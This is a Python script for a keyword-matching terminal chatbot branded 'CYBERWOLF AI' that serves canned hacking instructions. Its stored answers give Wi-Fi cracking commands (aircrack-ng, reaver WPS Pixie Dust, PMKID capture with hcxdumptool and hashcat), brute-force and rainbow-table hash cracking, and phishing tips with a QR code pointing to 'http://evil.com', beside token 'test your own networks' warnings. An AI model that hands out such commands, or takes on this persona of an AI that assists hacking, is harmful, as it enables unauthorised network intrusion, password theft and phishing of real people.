#!/usr/bin/env python3
"""
🐺 CYBERWOLF ENHANCED AI - Better Natural Language Understanding
"""

import sys
from rich.console import Console

console = Console()

class EnhancedAI:
    def __init__(self):
        self.knowledge = {
            'wifi': {
                'patterns': ['wifi', 'wireless', 'aircrack', 'aireplay', 'airodump', 'wpa', 'wpa2', 'network'],
                'response': """📡 WIFI HACKING

WITH WORDLIST:
aircrack-ng -w wordlist.txt capture-01.cap

WITHOUT WORDLIST (WPS attack):
reaver -i wlan0mon -b [BSSID] -K 1

WITHOUT WORDLIST (PMKID attack):
hcxdumptool -i wlan0mon -o capture.pcapng
hcxpcaptool -z hash.txt capture.pcapng
hashcat -m 16800 hash.txt

⚠️ Only test your own networks!"""
            },
            'nowordlist': {
                'patterns': ['no wordlist', 'without wordlist', 'crack without', 'no dictionary', 'without rockyou'],
                'response': """🔓 CRACKING WITHOUT WORDLIST

WIFI WPS PIXIE DUST:
sudo reaver -i wlan0mon -b [BSSID] -K 1

WIFI PMKID (no clients needed):
sudo hcxdumptool -i wlan0mon -o capture.pcapng
hcxpcaptool -z hash.txt capture.pcapng
hashcat -m 16800 hash.txt

HASH BRUTE FORCE (8 digits):
hashcat -m 1000 -a 3 hash.txt ?d?d?d?d?d?d?d?d

RAINBOW TABLES:
rcracki -h hash.txt -t /path/to/rainbow_tables/

⚠️ Brute force is SLOW without GPU!"""
            },
            'phishing': {
                'patterns': ['phish', 'phishing', 'social'],
                'response': """🎣 PHISHING

EMAIL: Clone login pages, use SET tool
SMS: Fake bank alerts, package delivery
QR: qrencode -o qr.png "http://evil.com"

Tools: Social-Engineer Toolkit, GoPhish, Evilginx2
Defense: 2FA, training, email filtering"""
            }
        }
    
    def get_response(self, q):
        q = q.lower()
        
        # Check for no wordlist first
        if any(x in q for x in ['no wordlist', 'without wordlist', 'crack without', 'no dictionary', 'without rockyou']):
            return self.knowledge['nowordlist']['response']
        
        # Check other topics
        for topic, data in self.knowledge.items():
            if topic == 'nowordlist':
                continue
            if any(p in q for p in data.get('patterns', [])):
                return data['response']
        
        return """🐺 I can help with:
- WiFi hacking (with or without wordlist)
- Phishing techniques
- Type 'crack without wordlist' for alternative methods!"""

def main():
    console.print("\n[bold green]🐺 CYBERWOLF AI[/]\n")
    console.print("[dim]Ask: wifi hacking, phishing, or 'crack without wordlist'[/]\n")
    
    ai = EnhancedAI()
    
    while True:
        try:
            user = input("You: ")
            if user.lower() in ['exit', 'quit']:
                console.print("[yellow]Goodbye! Stay ethical![/]")
                break
            resp = ai.get_response(user)
            console.print(f"[green]🤖 AI: {resp}[/]\n")
        except KeyboardInterrupt:
            break

if __name__ == "__main__":
    main()
